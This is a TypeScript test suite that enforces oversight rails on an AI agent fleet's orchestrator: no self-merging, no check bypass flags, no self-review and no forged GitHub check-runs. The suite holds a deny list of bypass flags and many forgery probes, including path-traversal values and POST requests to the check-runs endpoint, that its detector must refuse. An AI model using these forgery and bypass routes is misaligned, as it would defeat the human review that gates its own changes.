import { describe, it, expect, afterEach, afterAll, beforeAll, vi } from 'vitest'
import {
  LANES, NEVER_WRITE_PATHS, SECRET_PATH_PATTERNS, TRUST_ANCHOR_APPROVERS, TRUST_ANCHOR_FILES, loadLanes, readLaneModes,
  assertLiveLanesHaveScope,
} from '../../orchestrator/src/config.js'
import { matchesSecretPath, TEMPLATED_SECRET_PATTERNS } from '../../orchestrator/src/fragments.js'
import { throwawayPrivateKeyPem } from './pem-fixtures.js'
import { classifyImpact, HIGH_IMPACT_PATHS } from '../../orchestrator/src/impact.js'
import { checkScope } from '../../orchestrator/src/scope.js'
import { haltedOnGitHubFrom } from '../../orchestrator/src/killswitch.js'
import {
  catchAllViolations, codeownersMatcher, codeownersMatcherOf, codeownersRules, isCatchAllPattern, namedCodeownersMatcher,
  namedCodeownersMatcherOf, trackedFiles, trackedFilesUnder,
} from './codeowners.js'
import { codeOwnersOf, parseCodeOwners } from '../../orchestrator/src/board.js'
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join, posix } from 'node:path'
import { execFileSync, spawn, spawnSync, type ChildProcess } from 'node:child_process'
import ts from 'typescript'
import { parse as parseYaml } from 'yaml'
import { checkRunsViolations, orchestratorSources, statusesViolations, MISSING_CHECKS_FILE, REVIEW_AND_MERGE_FILE } from './forgery-rails.js'
import { commitSha as commitShaOf } from '../../orchestrator/src/gh.js'
import {
  runReviewCi, decideReviewGate, CI_DIFF_FLAGS, REVIEW_GATE_STANDING, reviewGateFailsClosed,
  isRepublishOnlyEvent, REVIEW_REPUBLISH_ACTIONS, reviewRequestFor, reviewRequestEventFromEnv, REVIEW_REQUEST_LOGIN,
  type CiContext, type ReviewCiDeps, type ReviewSetDecision,
} from '../../orchestrator/src/ci.js'
import { asksForSelfHostedMac, firstStepIsForkGuard, isSchedulableOnMacs, jobMergeGatingEvents, loadWorkflows as loadRunnerWorkflows, MAC_RUNNER_LABELS, needsClosure, resolveAll, resolveJob, type RawJob } from './workflow-runners.js'
import { claimDigest, DEFAULT_MAX_TURNS, HIGH_IMPACT_MAX_TURNS, DEFAULT_TIMEOUT_MS, HIGH_IMPACT_TIMEOUT_MS, REVIEWER_TOOLS, REVIEWER_HOME_PREFIX, REVIEWER_CREDENTIALS_RELPATH } from '../../orchestrator/src/review.js'
import { diffHash, cacheArtifactName, type ReviewCache, type CachedVerdict, type ReviewCacheKey } from '../../orchestrator/src/review-cache.js'
import type { Lane } from '../../orchestrator/src/config.js'
import { workspaceAliases } from '../../orchestrator/src/verify.js'
import { knopeVersionedPaths, knopeChangelogPath, releasePrShape } from '../../orchestrator/src/release-shape.js'
import type { VerifyReport } from '../../orchestrator/src/verify.js'
import './client-smoke-tier.js'

/** The PR's title and body every cache test below is reviewed against — the
 *  claim half of the review cache key (#2336). */
const CLAIM = { title: 'fix(ios): a change', body: 'Changes one thing, described accurately.' }
const CLAIM_DIGEST = claimDigest(CLAIM)

describe('rail: a live lane must have a write scope', () => {
  // Asserted against a synthetic lane, not the live config: every configured
  // lane defaults to `off`, so looping over them would execute no assertion at
  // all — a test that passes by never running its check.
  it('throws rather than running a live lane with an empty scope', () => {
    expect(() => assertLiveLanesHaveScope([{
      id: 'ios', mode: 'live', cap: 1, engine: 'claude',
      requireLabel: 'agent-dispatchable', vetoLabels: [],
      scope: { owned: [], notOwned: [] },
    }])).toThrow()
  })

  it('parses a non-empty scope for every configured lane', async () => {
    // Point lane modes at a fixture that cannot exist, rather than the real
    // ~/.llamenos-fleet/lanes.json: this test asserts fragment PARSING, not
    // anything about live/shadow state, and reading the operator's actual
    // runtime state would make the test's outcome depend on whatever that
    // machine happens to have turned on (e.g. assertLiveLanesHaveScope
    // throwing for a real live lane, for reasons unrelated to what this test
    // checks).
    const lanes = await loadLanes(process.cwd(), '/nonexistent/fixture-lanes.json')
    for (const l of lanes) {
      expect(l.scope.owned.length, `lane ${l.id} parsed no owned paths from its fragment`).toBeGreaterThan(0)
    }
  })
})

describe('rail: the fleet cannot merge its own changes', () => {
  it('classifies orchestrator source as high impact', () => {
    expect(classifyImpact(['orchestrator/src/tick.ts'], 1).impact).toBe('high')
  })
  it('classifies its own tests as high impact', () => {
    expect(classifyImpact(['tests/orchestrator/guards.test.ts'], 1).impact).toBe('high')
  })

  // `classifyImpact` only DESCRIBES a diff now — it gated nothing that
  // anything outside this process ever saw. The gate is GitHub's own
  // "require review from Code Owners" rule over CODEOWNERS, so the property
  // that has to hold is about REAL FILES, not about two lists of strings
  // agreeing with each other.
  //
  // The previous version of this test compared patterns with `startsWith`,
  // and passed on a CODEOWNERS in which sixteen of the auth/session/identity
  // rules matched nothing whatsoever: CODEOWNERS is gitignore syntax, where
  // `apps/worker/lib/auth` means a file NAMED `auth`, not `auth.ts`. The
  // string check could not see that, because a string check can only tell you
  // two lists agree — never that either one means anything. These two assert
  // against `git ls-files` with the same matcher GitHub uses.
  it('every HIGH_IMPACT_PATH matches at least one tracked file — a gate over nothing is not a gate', () => {
    const files = trackedFiles()
    for (const p of HIGH_IMPACT_PATHS) {
      expect(trackedFilesUnder(p, files).length, `HIGH_IMPACT_PATHS entry "${p}" matches no tracked file`)
        .toBeGreaterThan(0)
    }
  })

  it('CODEOWNERS owns every tracked file under every HIGH_IMPACT_PATH, by gitignore semantics', () => {
    const files = trackedFiles()
    const owner = namedCodeownersMatcher()
    const unowned: string[] = []
    for (const p of HIGH_IMPACT_PATHS) {
      for (const f of trackedFilesUnder(p, files)) {
        if (!owner.owns(f)) unowned.push(`${f} (under ${p})`)
      }
    }
    expect(unowned, `high-impact files with no CODEOWNERS owner:\n${unowned.join('\n')}`).toEqual([])
  })

  // fleet/verify's judge is vitest's MAIN process, and that process executes
  // the config. A root vitest config added later must be owned and described
  // as high-impact from its first commit — not once someone remembers.
  it('every root vitest config is code-owned and high impact', () => {
    const configs = trackedFiles().filter((f) => /^vitest\.[^/]+\.config\.ts$/.test(f))
    expect(configs).toContain('vitest.orchestrator.config.ts')
    expect(configs).toContain('vitest.unit.config.ts')
    const owner = namedCodeownersMatcher()
    for (const f of configs) {
      expect(owner.owns(f), `${f} has no CODEOWNERS owner`).toBe(true)
      expect(HIGH_IMPACT_PATHS, `${f} is missing from HIGH_IMPACT_PATHS`).toContain(f)
    }
  })

  // #1525. `prepareTestRoot` re-points every workspace package at the test
  // root by DERIVING the list from the trusted install, so a sixth package
  // needs no edit anywhere. This is the rail that keeps it derived: the
  // expected set is re-derived here, independently, from the root
  // `package.json` workspaces, and every one of them must come back with an
  // alias. A future edit that replaces the scan with a hardcoded list passes
  // only until the next package is added — at which point this fails.
  //
  // `trustedCheckout` is NOT the cwd: under fleet/verify this suite runs
  // inside a `git archive` export whose `node_modules` is a symlink to the
  // BASE checkout's install. Following it to its realpath names the checkout
  // that actually holds the workspace links, in both environments.
  it('every workspace package in the install is re-pointed at the test root — none enumerated', async () => {
    const trustedCheckout = dirname(realpathSync(join(process.cwd(), 'node_modules')))
    const manifest = JSON.parse(readFileSync(join(trustedCheckout, 'package.json'), 'utf8')) as {
      workspaces?: string[]
    }
    const patterns = manifest.workspaces ?? []
    expect(patterns.length, 'root package.json declares no workspaces').toBeGreaterThan(0)

    const dirs: string[] = []
    for (const pattern of patterns) {
      if (pattern.endsWith('/*')) {
        const parent = pattern.slice(0, -2)
        for (const name of readdirSync(join(trustedCheckout, parent))) dirs.push(posix.join(parent, name))
      } else {
        dirs.push(pattern)
      }
    }
    const expected = dirs
      .map((rel) => {
        const pkg = join(trustedCheckout, rel, 'package.json')
        if (!existsSync(pkg)) return undefined
        const name = (JSON.parse(readFileSync(pkg, 'utf8')) as { name?: string }).name
        return name === undefined ? undefined : { find: name, replacement: join('/export', rel) }
      })
      .filter((e): e is { find: string; replacement: string } => e !== undefined)
    expect(expected.length, 'no workspace package has a name').toBeGreaterThan(0)

    const aliases = await workspaceAliases(trustedCheckout, '/export')
    const missing = expected.filter((e) => !aliases.some((a) => a.find === e.find && a.replacement === e.replacement))
    expect(missing, `workspace packages with no alias into the test root: ${JSON.stringify(missing)}`).toEqual([])
  })

  // The generated entries land in `resolve.alias`. Vitest's own `test.alias`
  // merges into the same list with a precedence this gate does not control,
  // so a root config that starts declaring one must be a deliberate decision
  // made while reading this comment — not a silent re-opening of #1525.
  it('no root vitest config declares test.alias, which would merge ahead of the generated entries', () => {
    const configs = trackedFiles().filter((f) => /^vitest\.[^/]+\.config\.ts$/.test(f))
    expect(configs.length).toBeGreaterThan(0)
    for (const f of configs) {
      const src = readFileSync(join(process.cwd(), f), 'utf8')
      // The `test: { … }` block, brace-matched rather than regex-spanned: a
      // lazy `[\s\S]*?` runs straight past the block's closing brace and
      // finds the `alias:` in the sibling `resolve: { … }`, which every one
      // of these configs has. Read, never imported — this gate does not
      // execute the configs it judges.
      const open = src.indexOf('{', src.search(/\btest\s*:/))
      if (open < 0) continue
      let depth = 0
      let close = open
      for (; close < src.length; close++) {
        const ch = src[close]
        if (ch === '{') depth++
        else if (ch === '}' && --depth === 0) break
      }
      const block = src.slice(open, close)
      expect(/\balias\s*:/.test(block), `${f} declares test.alias — see #1525 before allowing it`).toBe(false)
    }
  })

  // #1087: `scripts/` is the infra lane's to write, so every script that
  // ENFORCES a check must still reach a human — a lane that can weaken the
  // gate judging it can widen its own authority. CODEOWNERS owns the
  // `check-*` and `test-*.sh` families as globs so a new one is owned from its
  // first commit; this pins that each such file is also described as high
  // impact, and that the named gates stay owned by name.
  it('every scripts/ gate — check-*, test-*.sh and the named gates — is code-owned and high impact', () => {
    const files = trackedFiles()
    const family = files.filter((f) => /^scripts\/(check-[^/]+|test-[^/]+\.sh)$/.test(f))
    expect(family).toContain('scripts/check-ipc-allowlist.sh')
    expect(family).toContain('scripts/test-orchestrator.sh')
    const named = [
      'scripts/typecheck-tests-gate.ts',
      'scripts/run-migrations.ts',
      'scripts/eslint-rules/no-inline-api-shape.js',
      'scripts/db-generate.ts',
      'scripts/image-smoke.sh',
      'scripts/verify-runtime.ts',
      'scripts/lib/test-reporter.sh',
    ]
    const owner = namedCodeownersMatcher()
    for (const f of [...family, ...named]) {
      expect(files, `${f} is not a tracked file`).toContain(f)
      expect(owner.owns(f), `${f} has no CODEOWNERS owner`).toBe(true)
      expect(classifyImpact([f], 1).impact, `${f} is not high impact`).toBe('high')
    }
    for (const f of family) {
      expect(HIGH_IMPACT_PATHS, `${f} is missing from HIGH_IMPACT_PATHS`).toContain(f)
    }
  })

  // #2825. A path no rule owns gets no auto-requested reviewer, and on a PR
  // `llamenos-auto` authored that auto-request is the ONLY thing that starts
  // `fleet/review` (`reviewTriggerLogins`, ci.ts — GitHub refuses to request
  // a PR's own author). So the context is created (#2806) and can then never
  // go green: #2805 (`deploy/docker/`) and #2824 (root `CLAUDE.md`, zero
  // pending reviewers) sat BLOCKED that way. Every tracked file must resolve
  // to an owner by GitHub's own last-match rule — which also catches a later
  // rule that names nobody, the CODEOWNERS spelling of "un-own this".
  it('every tracked file has a CODEOWNERS owner — an unowned path can never earn a fleet/review verdict', () => {
    const owner = codeownersMatcher()
    const unowned = trackedFiles().filter((f) => !owner.owns(f))
    expect(
      unowned,
      `${unowned.length} tracked file(s) resolve to no CODEOWNERS owner, so a PR touching only them gets no ` +
      `review request and its fleet/review can never go green (#2825):\n${unowned.slice(0, 40).join('\n')}`,
    ).toEqual([])
  })

  // GitHub resolves CODEOWNERS by the LAST matching rule. A catch-all
  // anywhere but first overrides every named entry above it — the secret
  // globs, the trust anchors, the gates — and with one owner today that
  // would change nothing visible, which is exactly how it would survive
  // until the day a second owner appears. First, exactly once, with an owner.
  it('the catch-all is the FIRST rule, appears once, and names an owner — so every named entry still wins', () => {
    expect(catchAllViolations(codeownersRules())).toEqual([])
  })

  // The all-path spellings the matcher (the `ignore` package, gitignore
  // semantics — the one board.ts resolves ownership with) treats as matching
  // EVERY path. Enumerated here so a change of matcher semantics shows up as
  // a diff; the detector itself does not read this list, it asks the matcher.
  const ALL_PATH_SPELLINGS = [
    '*', '**', '/**', '**/*', '/**/*', '/*', '**/**', '/**/**', '**/**/*', '***', '/***', '?*', '[!/]*',
  ]
  // Look like catch-alls and are not: each misses root-level files (a trailing
  // `/` means directories only) or is narrower than every path. Recognising
  // one as a catch-all would reject a legitimate named entry.
  const NOT_ALL_PATH_SPELLINGS = [
    '*/', '**/', '/**/', '*/**', '/*/**', '*/*', '**/*/', '**/*.*', '*.*', '**/.*', '**/*.pem', 'apps/', '/CODEOWNERS',
  ]

  it.each(ALL_PATH_SPELLINGS)('%s is recognised as a catch-all', (spelling) => {
    expect(isCatchAllPattern(spelling)).toBe(true)
  })

  it.each(NOT_ALL_PATH_SPELLINGS)('%s is not mistaken for a catch-all', (spelling) => {
    expect(isCatchAllPattern(spelling)).toBe(false)
  })

  // The reviewer's scenario (#2826): the catch-all re-added at the BOTTOM,
  // where last-match-wins lets it override every named entry. Run against the
  // real file's rules for every spelling and every position but the first —
  // the guard must fail, and the override must be real (the secret-shaped
  // glob's owner really does change), so this proves the failure is a
  // control failing rather than a hypothetical.
  describe.each(ALL_PATH_SPELLINGS)('a `%s` rule anywhere but first', (spelling) => {
    const real = codeownersRules()
    const [intruder] = parseCodeOwners(`${spelling} @intruder`)
    if (intruder === undefined) throw new Error(`${spelling} did not parse as a rule`)
    const positions = [1, Math.floor(real.length / 2), real.length]

    it.each(positions)('at index %i fails the placement guard', (at) => {
      const rules = [...real.slice(0, at), intruder, ...real.slice(at)]
      expect(catchAllViolations(rules).length, 'a displaced catch-all passed the guard').toBeGreaterThan(0)
    })

    it('overrides every named entry under last-match-wins — the hazard is real', () => {
      const rules = [...real, intruder]
      const secret = 'apps/worker/.env'
      expect(codeownersMatcherOf(real).owns(secret)).toBe(true)
      expect(codeOwnersOf(rules, secret)).toEqual(['intruder'])
      expect(codeOwnersOf(real, secret)).not.toContain('intruder')
    })

    it('does not leave the named matcher vacuous: it still excludes the intruder and keeps named entries', () => {
      const named = namedCodeownersMatcherOf([...real, intruder])
      expect(named.owns('apps/worker/.env'), 'named entries were lost').toBe(true)
      expect(named.owns('README.md'), 'the intruder was treated as a named entry').toBe(false)
    })
  })

  // The named-entry rails above use `namedCodeownersMatcher`, which drops
  // the catch-all. If it ever stopped dropping it, every one of them would
  // pass with the named entry deleted. Proved on the real file: some tracked
  // file must be owned ONLY through the catch-all.
  it('the named-entry rails are not answered by the catch-all', () => {
    const all = codeownersMatcher()
    const named = namedCodeownersMatcher()
    const onlyViaCatchAll = trackedFiles().filter((f) => all.owns(f) && !named.owns(f))
    expect(onlyViaCatchAll, 'no tracked file is owned only via the catch-all — the named matcher is not excluding it')
      .toContain('README.md')
  })
})

/**
 * A grep, deliberately, and the ONE place in this suite where that is the
 * right instrument: it guards a property of the ARGV, of which there is no
 * behaviour to assert beyond "nobody wrote the flag".
 *
 * Two invariants, both true of this repo today:
 *   - the fleet never bypasses a PR's checks. No `--admin`, no `--force`, no
 *     `--bypass`, anywhere under `orchestrator/`. The operator's standing
 *     rule is per-command: nothing bypasses checks unless they say so, for
 *     that command.
 *   - the fleet never posts a GitHub REVIEW. `postReview` records the
 *     non-author verdict as a COMMENT; an approving review is one ruleset
 *     edit away from being an approval the fleet grants itself.
 *
 * `--match-head-commit` is not mentioned here at all any more: `mergePr` and
 * its pin are gone, because the fleet no longer merges anything. What
 * replaced the pin is a property of the platform — a check run attaches to
 * ONE commit, so a push moves the head and the new head carries no green
 * `fleet/verify` or `fleet/review` of its own. See the merge-call block
 * below for what does remain.
 */
describe('rail: the fleet never bypasses a PR\'s checks, and never reviews', () => {
  it('finds orchestrator sources to scan at all — the grep must not pass vacuously', () => {
    expect(orchestratorSources().length).toBeGreaterThan(10)
  })

  const GH_CALL = /gh\(\s*\[[^\]]*\]/g
  const ghCalls = (text: string): string[] => text.match(GH_CALL) ?? []

  /**
   * Whole-file, NOT scoped to a `gh([...])` literal. A scan that only reads
   * literal argv arrays is evaded by hoisting one:
   *
   *     const args = ['pr', 'merge', pr, '--admin']
   *     await gh(args)
   *
   * None of these strings has any legitimate reason to appear anywhere under
   * `orchestrator/src` — not in argv, not in a variable, not in prose — so
   * the file text is the right granularity and there is no false positive to
   * trade away for it. `--approve`/`--request-changes` are here for the same
   * reason: the fleet records the non-author verdict as a COMMENT, and an
   * approving review is one ruleset edit from being an approval it grants
   * itself.
   */
  const FORBIDDEN_ANYWHERE = ['--admin', '--bypass', '--approve', '--request-changes']

  it('contains no bypass or review flag anywhere, however the argv is built', () => {
    for (const { file, text } of orchestratorSources()) {
      for (const flag of FORBIDDEN_ANYWHERE) {
        expect(text, `${file} contains ${flag}`).not.toContain(flag)
      }
    }
  })

  /**
   * The fleet must never ask "who am I?" and compare that to a PR's author.
   *
   * This is not hypothetical tidiness — it encodes a decision already taken
   * twice. A proposal to "verify unless the author is the human owner" was
   * rejected because the fleet pushed with the operator's own account, so
   * author login could not discriminate anything. Now the opposite holds:
   * the fleet authors as a dedicated machine user and the sole code owner
   * approves, because GitHub forbids self-approval. Either way, an identity
   * check here would be wrong — and in the second arrangement it would
   * silently do the wrong thing rather than fail.
   *
   * Authors ARE read (`PrFacts.reviews`), but only to render; nothing
   * compares them. These are the calls that would introduce a self-identity
   * to compare against.
   */
  it('never resolves its own GitHub identity', () => {
    for (const { file, text } of orchestratorSources()) {
      // Argv-aware rather than literal-string: `'api', 'user'` with the exact
      // spacing was trivially evaded by `gh(['api','/user'])`. Any `user`
      // path segment inside a gh call is the thing to catch, however spaced
      // or quoted.
      for (const call of ghCalls(text)) {
        for (const seg of ["'user'", '"user"', "'/user'", '"/user"']) {
          expect(call, `${file}: gh call resolves the authenticated user (${seg})`).not.toContain(seg)
        }
      }
      // GraphQL's `viewer` has no other meaning in this codebase, so the bare
      // word is forbidden outright — no construction evades it.
      expect(text, `${file} uses the GraphQL viewer (self) field`).not.toMatch(/\bviewer\b/)
    }
  })

  it('finds gh calls to scan — the grep must not pass vacuously', () => {
    const total = orchestratorSources().reduce((n, { text }) => n + ghCalls(text).length, 0)
    expect(total).toBeGreaterThan(5)
  })

  // `--force` is the one that CANNOT be whole-file: `git worktree remove
  // --force` is a legitimate, unrelated use, and a rail that fires on correct
  // code gets trained away rather than fixed. Scoped to gh argv, where it
  // would mean force-pushing or forcing a merge.
  it('passes no --force to gh', () => {
    for (const { file, text } of orchestratorSources()) {
      for (const call of ghCalls(text)) {
        expect(call, `${file}: gh call passes --force`).not.toContain('--force')
      }
    }
  })

  /**
   * `mergePr` and its `--match-head-commit` pin are gone from the AUTONOMOUS
   * fleet: `tick.ts`'s own dispatch loop still never merges anything itself.
   * What replaced the pin is a property of the platform — a check run is
   * attached to ONE commit, so a push moves the head and the new head
   * carries no green `fleet/verify` or `fleet/review` of its own, and
   * auto-merge does not fire.
   *
   * Three `gh pr merge` calls exist now, not two: `review-and-merge.ts`
   * added the OPERATOR-invoked `llamenos-fleet review-and-merge <pr>`
   * command, which is a human running a named command against a named PR —
   * a different act from the autonomous tick loop deciding to arm
   * auto-merge on its own. Its one real, `--squash` merge is
   * reached only after `runReviewAndMerge` has independently re-verified
   * every required check (including a fresh `fleet/review`) is green on an
   * unmoved head (`evaluateMergeReadiness`) — GitHub is still what actually
   * enforces the gate; this call cannot skip a red check GitHub would
   * refuse. It is confined to exactly that one file and never carries
   * `--auto`/`--disable-auto` (a real merge is neither arming nor
   * un-arming). The original pair survives unchanged: one ARMS GitHub's
   * auto-merge for the autonomous fleet, reached only after mechanical
   * verification and the non-author review have both passed; one can only
   * UN-arm, for a PR an earlier attempt armed before this one rejected it.
   * Any OTHER shape — a bare merge with none of `--auto`/`--disable-auto`/
   * `--squash`, or a fourth call anywhere, or the real merge appearing
   * outside `review-and-merge.ts` — would be this process deciding
   * something that is GitHub's to decide.
   */
  it('invokes `gh pr merge` only to arm/un-arm auto-merge, or to squash-merge from review-and-merge.ts alone', () => {
    const PR_MERGE = /\[\s*'pr'\s*,\s*'merge'[^\]]*\]/g
    const REVIEW_AND_MERGE_FILE = join(process.cwd(), 'orchestrator', 'src', 'review-and-merge.ts')
    const arms: string[] = []
    const disarms: string[] = []
    const realMerges: { file: string; call: string }[] = []
    const unknown: string[] = []
    for (const { file, text } of orchestratorSources()) {
      for (const call of text.match(PR_MERGE) ?? []) {
        const isArm = call.includes("'--auto'")
        const isDisarm = call.includes("'--disable-auto'")
        const isRealMerge = call.includes("'--squash'")
        if (isArm) arms.push(call)
        else if (isDisarm) disarms.push(call)
        else if (isRealMerge) realMerges.push({ file, call })
        else unknown.push(`${file}: ${call}`)
      }
    }
    expect(unknown, 'gh pr merge call(s) that neither arm, un-arm, nor squash-merge').toEqual([])
    expect(arms).toHaveLength(1)
    expect(disarms).toHaveLength(1)
    expect(realMerges).toHaveLength(1)
    expect(realMerges[0]?.file, 'a real (squash) gh pr merge exists outside review-and-merge.ts')
      .toBe(REVIEW_AND_MERGE_FILE)
    // No `gh pr merge` may carry `--delete-branch`. This rail used to require
    // the opposite, and that inversion IS #1804: `gh` refuses the flag when the
    // target branch has a merge queue ("Cannot use `-d` or `--delete-branch`
    // when merge queue enabled"), so every arming call failed and the fleet
    // merged nothing unattended while still reviewing and verifying correctly.
    // Branch hygiene is the repository's `delete_branch_on_merge` setting's
    // job, not a flag this process passes.
    for (const call of [...arms, ...disarms, ...realMerges.map((m) => m.call)]) {
      expect(call, 'gh pr merge must not pass --delete-branch — a merge queue refuses it')
        .not.toContain("'--delete-branch'")
    }
  })

  /**
   * Where `check-runs` may appear OUTSIDE `review-and-merge.ts`: only as the
   * tail of the read `repos/${REPO}/commits/${commitSha(x)}/check-runs`, with
   * `REPO` and `commitSha` resolving to `gh.ts`'s own exports — see
   * `checkRunsViolations` in `forgery-rails.ts` for the full shape.
   *
   * Why the SHA is pinned rather than any `${…}` accepted (#1673's security
   * review): the rail's previous anchor matched the interpolation's TEXT, never
   * its value, and `fetch`/`gh api` resolve a `..` (or `%2e%2e`) segment under
   * WHATWG URL rules — so `commits/${'..'}/check-runs` reached
   * `repos/{R}/check-runs`, the endpoint that CREATES a check run. A 40-hex SHA
   * has no dot, percent sign or slash to resolve.
   *
   * This is defence in depth, not the boundary. A text rail cannot see a path
   * assembled from pieces (`'check' + '-runs'`); what decides forgery
   * resistance is that a PAT cannot create a check run, and only
   * `review-and-merge.ts` may import the App credential that can — the rail in
   * `credential-boundary.test.ts`.
   */
  it('creates a check-run from exactly one file (review-and-merge.ts)', () => {
    const sources = orchestratorSources()

    // Every other file naming the endpoint is confined to the pinned read.
    expect(checkRunsViolations(sources, REVIEW_AND_MERGE_FILE), 'a file other than review-and-merge.ts names check-runs outside the pinned read').toEqual([])

    // And that one file must ACTUALLY post there. Deleting the request and
    // leaving the module comment behind kept this rail green when it was
    // deliberately sabotaged — the same false-green shape as a check once
    // satisfied by a YAML *comment* naming a config file. The endpoint in
    // prose is not the endpoint in a request.
    const permitted = sources.find((h) => h.file === REVIEW_AND_MERGE_FILE)
    expect(permitted?.text, 'the one permitted file mentions the endpoint but does not POST to it')
      .toMatch(/method:\s*'POST'[\s\S]{0,200}check-runs`/)

    // The reader this rail was relaxed for must still be there and still be
    // admitted — a rail that admitted nobody would also pass the clause above.
    expect(sources.find((s) => s.file === MISSING_CHECKS_FILE)?.text, 'missing-checks.ts no longer reads check-runs through commitSha')
      .toContain('/commits/${commitSha(sha)}/check-runs')
  })

  /**
   * Break the rail on purpose (the repo's rule: verify a gate by injecting the
   * defect it claims to catch, not by reading the regex). Each case is a
   * forgery or false-green that an earlier shape of this rail admitted.
   */
  describe('the check-runs rail refuses what it exists to refuse', () => {
    // Probes are placed at missing-checks.ts's path: it is the one admitted
    // reader, so a forgery written there is the one this rail must still see.
    const IMPORTS = "import { REPO, commitSha } from './gh.js'\n"
    const violationsOf = (text: string): string[] => checkRunsViolations([{ file: MISSING_CHECKS_FILE, text: IMPORTS + text }], REVIEW_AND_MERGE_FILE)

    it('admits missing-checks.ts exactly as it stands', () => {
      expect(checkRunsViolations([{ file: MISSING_CHECKS_FILE, text: readFileSync(MISSING_CHECKS_FILE, 'utf8') }], REVIEW_AND_MERGE_FILE)).toEqual([])
    })

    it('admits a pinned read in a request', () => {
      expect(violationsOf('const r = await pagedJson(`repos/${REPO}/commits/${commitSha(sha)}/check-runs?per_page=100`)')).toEqual([])
    })

    it('refuses a pinned read in any file but missing-checks.ts — main admits none, and this admits one', () => {
      const other = join(process.cwd(), 'orchestrator', 'src', 'other.ts')
      const text = IMPORTS + 'const r = await pagedJson(`repos/${REPO}/commits/${commitSha(sha)}/check-runs?per_page=100`)'
      expect(checkRunsViolations([{ file: other, text }], REVIEW_AND_MERGE_FILE)).not.toEqual([])
    })

    // The value is what the pin is for: commitSha must refuse every segment
    // a URL parser would resolve, and hand a real SHA back unchanged.
    it('commitSha refuses anything but a 40-hex SHA', () => {
      const sha = 'a'.repeat(40)
      expect(commitShaOf(sha)).toBe(sha)
      for (const bad of ['..', '.', '%2e%2e', '%2E%2E', 'a/b', '', `${sha}/..`, sha.toUpperCase(), 'a'.repeat(64), `${sha}?`]) {
        expect(() => commitShaOf(bad), JSON.stringify(bad)).toThrow()
      }
    })

    it('refuses a file whose only check-runs reference is a comment naming the read', () => {
      expect(violationsOf('// reads commits/${commitSha(sha)}/check-runs\nexport const x = 1\n')).not.toEqual([])
      expect(violationsOf('/** GET repos/R/commits/${sha}/check-runs */\nexport const x = 1\n')).not.toEqual([])
    })

    it('refuses a comment alibi beside a write to the bare endpoint', () => {
      const forged = [
        '// the read is commits/${commitSha(sha)}/check-runs',
        'await appApiRequest(http, { method, url: `${GITHUB_API}/repos/${REPO}/check-runs`, body }, secrets, "x")',
      ].join('\n')
      expect(violationsOf(forged)).not.toEqual([])
    })

    // The reviewer's counter-example: the bare endpoint, a write whose method
    // reaches the request indirectly (so no `method: 'POST'` literal and no
    // `-f`), in a file that is not review-and-merge.ts, with the read's
    // path named alongside it.
    it('refuses a write to repos/${REPO}/check-runs outside review-and-merge.ts', () => {
      const forged = [
        'const method = "POST"',
        'const read = `repos/${REPO}/commits/${commitSha(sha)}/check-runs?per_page=100`',
        'const token = await mintInstallationToken(http, secrets, "x")',
        'await fetchAppHttp(http, { method, url: `${GITHUB_API}/repos/${REPO}/check-runs`, headers: { a: token } }, secrets, "x")',
      ].join('\n')
      expect(violationsOf(forged)).not.toEqual([])
    })

    // Each shape is written beside a legitimate pinned read, because that is
    // what defeated the windowed rail: the read supplied the alibi, and the
    // write token was one the pattern could not see.
    const READ = 'const read = `repos/${REPO}/commits/${commitSha(sha)}/check-runs?per_page=100`\n'
    it.each([
      ['object shorthand method', 'const method = "POST"\nfetch(`https://api.github.com/repos/${REPO}/check-runs`, { method })'],
      ['double-quoted method', 'fetch(`${U}/repos/${REPO}/check-runs`, { method: "POST" })'],
      ['template-literal method', 'fetch(`${U}/repos/${REPO}/check-runs`, { method: `POST` })'],
      ['gh -X argv', "gh(['api', '-X', 'POST', `repos/${REPO}/check-runs`])"],
      ['gh --method argv', "gh(['api', '--method', 'POST', `repos/${REPO}/check-runs`])"],
      ['curl argv', "run(['curl', '-d', '{}', `https://api.github.com/repos/${REPO}/check-runs`])"],
      ['PATCH of an existing run', 'const method = "PATCH"\nfetch(`${U}/repos/${REPO}/check-runs/${id}`, { method, body: "{\\"conclusion\\":\\"success\\"}" })'],
      ['method pushed out of any window', 'fetch(`${U}/repos/${REPO}/check-runs`, { headers: {\n' + '  a: "' + 'x'.repeat(900) + '",\n}, method: \'POST\' })'],
      ['path traversal out of the read', 'fetch(`${U}/repos/${REPO}/commits/${commitSha(sha)}/check-runs/../../check-runs`)'],
      ['a longer path after the read', 'gh(["api", `repos/${REPO}/commits/${commitSha(sha)}/check-runs/${id}`])'],
      // #1673's security review: traversal carried in the interpolated VALUE,
      // before check-runs. Each resolves to repos/{R}/check-runs.
      ['a literal dot-segment ref', "gh(['api', `repos/${REPO}/commits/${'..'}/check-runs`])"],
      ['a variable holding a dot-segment', "const up = '..'\ngh(['api', `repos/${REPO}/commits/${up}/check-runs`])"],
      ['a percent-encoded dot-segment', "gh(['api', `repos/${REPO}/commits/${'%2e%2e'}/check-runs`])"],
      ['an unvalidated sha parameter', "const read = (sha: string) => gh(['api', `repos/${REPO}/commits/${sha}/check-runs`])"],
      ['a dot-segment read with a POST beside it', "const r = await fetch(`${U}/repos/${REPO}/commits/${'..'}/check-runs`, { method: 'POST', body })"],
      // Shapes that keep commitSha in the braces but defeat it some other way.
      ['a local commitSha shadowing gh.ts', "const x = (s: string) => s\nconst f = (commitSha: (s: string) => string) => `repos/${REPO}/commits/${commitSha('..')}/check-runs`"],
      ['commitSha from another module', "import { commitSha as cs } from './other-gh.js'\nconst r = `repos/${REPO}/commits/${cs(sha)}/check-runs`"],
      ['a tagged template that rebuilds the path', 'const r = rebuild`repos/${REPO}/commits/${commitSha(sha)}/check-runs`'],
      ['a quote inside the template, then traversal', "const r = `repos/${REPO}/commits/${commitSha(sha)}/check-runs'/../../../${tail}`"],
      ['a prefix that puts the read in the query', 'const r = `${U}/repos/${REPO}/${x}?/commits/${commitSha(sha)}/check-runs`'],
      ['an escape that hides the spelling from a text scan', "gh(['api', `repos/${REPO}/check\\-runs`, '-X', 'POST'])"],
    ])('refuses %s', (_name, text) => {
      expect(violationsOf(READ + text), 'beside a pinned read').not.toEqual([])
      expect(violationsOf(text), 'alone').not.toEqual([])
    })

    it('does not let one pinned read alibi a bare mention in the same file', () => {
      const text = [
        'const a = `repos/${REPO}/commits/${commitSha(sha)}/check-runs`',
        'const b = `repos/${REPO}/check-runs`',
      ].join('\n')
      expect(violationsOf(text)).not.toEqual([])
    })
